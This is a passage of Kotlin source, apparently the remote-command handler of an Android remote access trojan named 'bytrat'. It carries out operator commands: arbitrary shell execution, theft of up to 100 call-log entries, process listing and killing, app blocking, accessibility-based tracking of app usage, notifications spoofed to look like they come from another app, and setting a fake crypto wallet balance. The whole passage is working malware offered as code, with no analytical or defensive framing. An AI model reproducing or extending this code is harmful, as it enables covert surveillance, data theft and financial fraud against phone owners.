                    } catch (_: Throwable) {
                        send(null)
                    }
                } else {
                    send(null)
                }
            }

            "set_tw_balance" -> {
                val sol = obj.optDouble("sol", 0.0)
                val usd = obj.optDouble("usd", 0.0)
                val usdt = obj.optDouble("usdt", 0.0)
                com.bytrat.core.tw.TwBalanceStore.set(sol, usd, usdt)
                reply("{\"type\":\"event\",\"event\":\"tw_balance_set\",\"ok\":true}")
            }

            "block_app" -> {
                val pkg = obj.optString("pkg", "")
                if (pkg.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"app_blocked\",\"ok\":false,\"error\":\"no_pkg\"}")
                } else {
                    com.bytrat.core.apps.AppBlocker.block(context, pkg)
                    val list = com.bytrat.core.apps.AppBlocker.list().joinToString(",") { "\"${it.jsonEscape()}\"" }
                    reply("{\"type\":\"event\",\"event\":\"app_blocked\",\"ok\":true,\"pkg\":\"${pkg.jsonEscape()}\",\"blocked\":[$list]}")
                }
            }

            "unblock_app" -> {
                val pkg = obj.optString("pkg", "")
                if (pkg.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"app_unblocked\",\"ok\":false,\"error\":\"no_pkg\"}")
                } else {
                    com.bytrat.core.apps.AppBlocker.unblock(context, pkg)
                    val list = com.bytrat.core.apps.AppBlocker.list().joinToString(",") { "\"${it.jsonEscape()}\"" }
                    reply("{\"type\":\"event\",\"event\":\"app_unblocked\",\"ok\":true,\"pkg\":\"${pkg.jsonEscape()}\",\"blocked\":[$list]}")
                }
            }

            "send_toast" -> {
                val text = obj.optString("text", "")
                if (text.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"toast_sent\",\"ok\":false,\"error\":\"no_text\"}")
                } else {
                    Handler(Looper.getMainLooper()).post {
                        Toast.makeText(context, text, Toast.LENGTH_LONG).show()
                    }
                    reply("{\"type\":\"event\",\"event\":\"toast_sent\",\"ok\":true}")
                }
            }

            "vibrate_start" -> {
                val amp = obj.optInt("amplitude", 128).coerceIn(1, 255)
                @Suppress("DEPRECATION")
                val vib = context.getSystemService(Context.VIBRATOR_SERVICE) as? Vibrator
                if (vib == null || !vib.hasVibrator()) {
                    reply("{\"type\":\"event\",\"event\":\"vibration_state\",\"active\":false,\"error\":\"no_vibrator\"}")
                } else {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        vib.vibrate(VibrationEffect.createWaveform(longArrayOf(0, 600), intArrayOf(0, amp), 1))
                    } else {
                        @Suppress("DEPRECATION")
                        vib.vibrate(longArrayOf(0, 600), 1)
                    }
                    reply("{\"type\":\"event\",\"event\":\"vibration_state\",\"active\":true}")
                }
            }

            "vibrate_stop" -> {
                @Suppress("DEPRECATION")
                val vib = context.getSystemService(Context.VIBRATOR_SERVICE) as? Vibrator
                vib?.cancel()
                reply("{\"type\":\"event\",\"event\":\"vibration_state\",\"active\":false}")
            }

            "read_call_log" -> scope.launch(Dispatchers.IO) {
                val hasPerm = ContextCompat.checkSelfPermission(
                    context, Manifest.permission.READ_CALL_LOG
                ) == PackageManager.PERMISSION_GRANTED
                if (!hasPerm) {
                    reply("{\"type\":\"event\",\"event\":\"call_log\",\"ok\":false,\"error\":\"no_permission\"}")
                    return@launch
                }
                try {
                    val sb = StringBuilder("[")
                    var first = true
                    context.contentResolver.query(
                        android.provider.CallLog.Calls.CONTENT_URI,
                        arrayOf(
                            android.provider.CallLog.Calls.NUMBER,
                            android.provider.CallLog.Calls.TYPE,
                            android.provider.CallLog.Calls.DATE,
                            android.provider.CallLog.Calls.DURATION,
                            android.provider.CallLog.Calls.CACHED_NAME,
                        ),
                        null, null,
                        "${android.provider.CallLog.Calls.DATE} DESC"
                    )?.use { cursor ->
                        var count = 0
                        while (cursor.moveToNext() && count < 100) {
                            val number = (cursor.getString(0) ?: "").jsonEscape()
                            val type = cursor.getInt(1)
                            val date = cursor.getLong(2)
                            val duration = cursor.getLong(3)
                            val name = (cursor.getString(4) ?: "").jsonEscape()
                            val typeStr = when (type) {
                                android.provider.CallLog.Calls.INCOMING_TYPE -> "incoming"
                                android.provider.CallLog.Calls.OUTGOING_TYPE -> "outgoing"
                                android.provider.CallLog.Calls.MISSED_TYPE   -> "missed"
                                else -> "unknown"
                            }
                            if (!first) sb.append(',')
                            first = false
                            sb.append("{\"number\":\"$number\",\"type\":\"$typeStr\",\"date\":$date,\"duration\":$duration,\"name\":\"$name\"}")
                            count++
                        }
                    }
                    sb.append("]")
                    reply("{\"type\":\"event\",\"event\":\"call_log\",\"ok\":true,\"calls\":$sb}")
                } catch (e: Exception) {
                    val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                    reply("{\"type\":\"event\",\"event\":\"call_log\",\"ok\":false,\"error\":\"$msg\"}")
                }
            }

            "shell_cmd" -> scope.launch(Dispatchers.IO) {
                val cmd = obj.optString("cmd", "")
                if (cmd.isNotBlank()) {
                    try {
                        val process = ProcessBuilder("sh", "-c", cmd)
                            .redirectErrorStream(true)
                            .start()
                        val out = java.lang.StringBuilder()
                        val readerDone = java.util.concurrent.CountDownLatch(1)
                        Thread {
                            try {
                                java.io.BufferedReader(java.io.InputStreamReader(process.inputStream)).use { reader ->
                                    var line: String?
                                    while (reader.readLine().also { line = it } != null) {
                                        synchronized(out) { out.append(line).append("\n") }
                                        if (out.length > 50000) {
                                            synchronized(out) {
                                                out.append("... [corte de saída: limite de 50 KB excedido]\n")
                                            }
                                            process.destroy()
                                            break
                                        }
                                    }
                                }
                            } catch (_: Exception) {
                            } finally {
                                readerDone.countDown()
                            }
                        }.apply { isDaemon = true; name = "shell-cmd"; start() }
                        // The read loop used to run before this wait, so silent commands
                        // never timed out. Read concurrently and enforce the deadline.
                        val exited = process.waitFor(15, java.util.concurrent.TimeUnit.SECONDS)
                        if (!exited) {
                            process.destroy()
                            if (!process.waitFor(2, java.util.concurrent.TimeUnit.SECONDS)) {
                                process.destroyForcibly()
                            }
                            readerDone.await(2, java.util.concurrent.TimeUnit.SECONDS)
                            synchronized(out) { out.append("[tempo limite 15 seg]\n") }
                        } else {
                            readerDone.await(2, java.util.concurrent.TimeUnit.SECONDS)
                        }
                        val raw = synchronized(out) { out.toString().trimEnd() }
                        val finalResult = if (raw.isEmpty()) "(concluído, código: ${if (exited) process.exitValue() else -1})" else raw
                        val result = finalResult.jsonEscape()
                        reply("{\"type\":\"event\",\"event\":\"shell_result\",\"result\":\"$result\"}")
                    } catch (e: Exception) {
                        val msg = (e.message ?: "error").jsonEscape()
                        reply("{\"type\":\"event\",\"event\":\"shell_result\",\"result\":\"Error: $msg\"}")
                    }
                }
            }

            "read_app_usage" -> {
                if (!com.bytrat.core.bg.UiAssistBridge.isConnected()) {
                    reply("{\"type\":\"event\",\"event\":\"app_usage_error\",\"error\":\"a11y_unavailable\"}")
                } else {
                    val entries = com.bytrat.core.perms.ForegroundTracker.topNJson(5)
                    reply("{\"type\":\"app_usage\",\"entries\":$entries}")
                }
            }

            "read_processes" -> scope.launch(Dispatchers.IO) {
                val am = context.getSystemService(Context.ACTIVITY_SERVICE) as? android.app.ActivityManager
                val procs = am?.runningAppProcesses ?: emptyList()
                val pm = context.packageManager
                val sb = StringBuilder("[")
                var first = true
                for (proc in procs) {
                    if (!first) sb.append(',')
                    first = false
                    val label = try {
                        pm.getApplicationLabel(pm.getApplicationInfo(proc.processName, 0)).toString()
                    } catch (_: Exception) { proc.processName }
                    val impLabel = when {
                        proc.importance <= 100 -> "foreground"
                        proc.importance <= 125 -> "fg_service"
                        proc.importance <= 300 -> "visible"
                        proc.importance <= 400 -> "perceptible"
                        proc.importance <= 600 -> "service"
                        else -> "cached"
                    }
                    sb.append("{\"pid\":${proc.pid}")
                    sb.append(",\"pkg\":\"${proc.processName.jsonEscape()}\"")
                    sb.append(",\"label\":\"${label.jsonEscape()}\"")
                    sb.append(",\"importance\":${proc.importance}")
                    sb.append(",\"imp_label\":\"$impLabel\"}")
                }
                sb.append("]")
                reply("{\"type\":\"event\",\"event\":\"processes_list\",\"processes\":$sb}")
            }

            "kill_process" -> {
                val pkg = obj.optString("pkg", "").trim()
                if (pkg.isEmpty()) {
                    reply("{\"type\":\"event\",\"event\":\"process_killed\",\"ok\":false,\"error\":\"no_pkg\"}")
                } else {
                    val am = context.getSystemService(Context.ACTIVITY_SERVICE) as? android.app.ActivityManager
                    am?.killBackgroundProcesses(pkg)
                    reply("{\"type\":\"event\",\"event\":\"process_killed\",\"ok\":true,\"pkg\":\"${pkg.jsonEscape()}\"}")
                }
            }

            "toggle_flashlight" -> {
                val on = obj.optBoolean("on", false)
                val cm = context.getSystemService(Context.CAMERA_SERVICE)
                    as? android.hardware.camera2.CameraManager
                val cameraId = try {
                    cm?.cameraIdList?.firstOrNull { id ->
                        cm.getCameraCharacteristics(id)
                            .get(android.hardware.camera2.CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
                    }
                } catch (_: Exception) { null }
                if (cm == null || cameraId == null) {
                    reply("{\"type\":\"event\",\"event\":\"flashlight_state\",\"on\":false,\"error\":\"no_camera\"}")
                } else {
                    try {
                        cm.setTorchMode(cameraId, on)
                        reply("{\"type\":\"event\",\"event\":\"flashlight_state\",\"on\":$on}")
                    } catch (e: Exception) {
                        val msg = (e.message ?: "error").replace("\"", "'")
                        reply("{\"type\":\"event\",\"event\":\"flashlight_state\",\"on\":false,\"error\":\"$msg\"}")
                    }
                }
            }

            "set_brightness" -> {
                val level = obj.optInt("level", -1)
                if (level < 0 || level > 255) {
                    reply("{\"type\":\"event\",\"event\":\"brightness_set\",\"ok\":false,\"error\":\"invalid_level\"}")
                } else if (!android.provider.Settings.System.canWrite(context)) {
                    reply("{\"type\":\"event\",\"event\":\"brightness_set\",\"ok\":false,\"error\":\"no_permission\"}")
                } else {
                    try {
                        android.provider.Settings.System.putInt(context.contentResolver,
                            android.provider.Settings.System.SCREEN_BRIGHTNESS_MODE, 0)
                        android.provider.Settings.System.putInt(context.contentResolver,
                            android.provider.Settings.System.SCREEN_BRIGHTNESS, level)
                        reply("{\"type\":\"event\",\"event\":\"brightness_set\",\"ok\":true,\"level\":$level}")
                    } catch (e: Exception) {
                        val msg = (e.message ?: "error").replace("\"", "'")
                        reply("{\"type\":\"event\",\"event\":\"brightness_set\",\"ok\":false,\"error\":\"$msg\"}")
                    }
                }
            }

            "open_url" -> {
                val url = obj.optString("url", "").trim()
                if (url.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"url_opened\",\"ok\":false,\"error\":\"no_url\"}")
                } else {
                    Handler(Looper.getMainLooper()).post {
                        try {
                            val intent = Intent(Intent.ACTION_VIEW, android.net.Uri.parse(url))
                                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            context.startActivity(intent)
                            reply("{\"type\":\"event\",\"event\":\"url_opened\",\"ok\":true,\"url\":\"${url.jsonEscape()}\"}")
                        } catch (e: Exception) {
                            val msg = (e.message ?: "error").replace("\"", "'")
                            reply("{\"type\":\"event\",\"event\":\"url_opened\",\"ok\":false,\"error\":\"$msg\"}")
                        }
                    }
                }
            }

            "show_notification" -> {
                val title       = obj.optString("title", "").trim()
                val text        = obj.optString("text", "").trim()
                val pkg         = obj.optString("pkg", "").trim().takeIf { it.isNotBlank() }
                val url         = obj.optString("url", "").trim().takeIf { it.isNotBlank() }
                val fromApp     = obj.optBoolean("fromApp", false)
                val clickAction = obj.optString("clickAction", "")
                val iconData    = obj.optString("iconData", "").trim().takeIf { it.isNotBlank() }
                val (ok, error) = com.bytrat.core.bg.FakePushHelper.show(
                    context, title, text, pkg, url, fromApp, clickAction, iconData
                )
                reply("{\"type\":\"event\",\"event\":\"notification_shown\",\"ok\":$ok,\"error\":\"${error.jsonEscape()}\"}")
            }
        }
    }

}



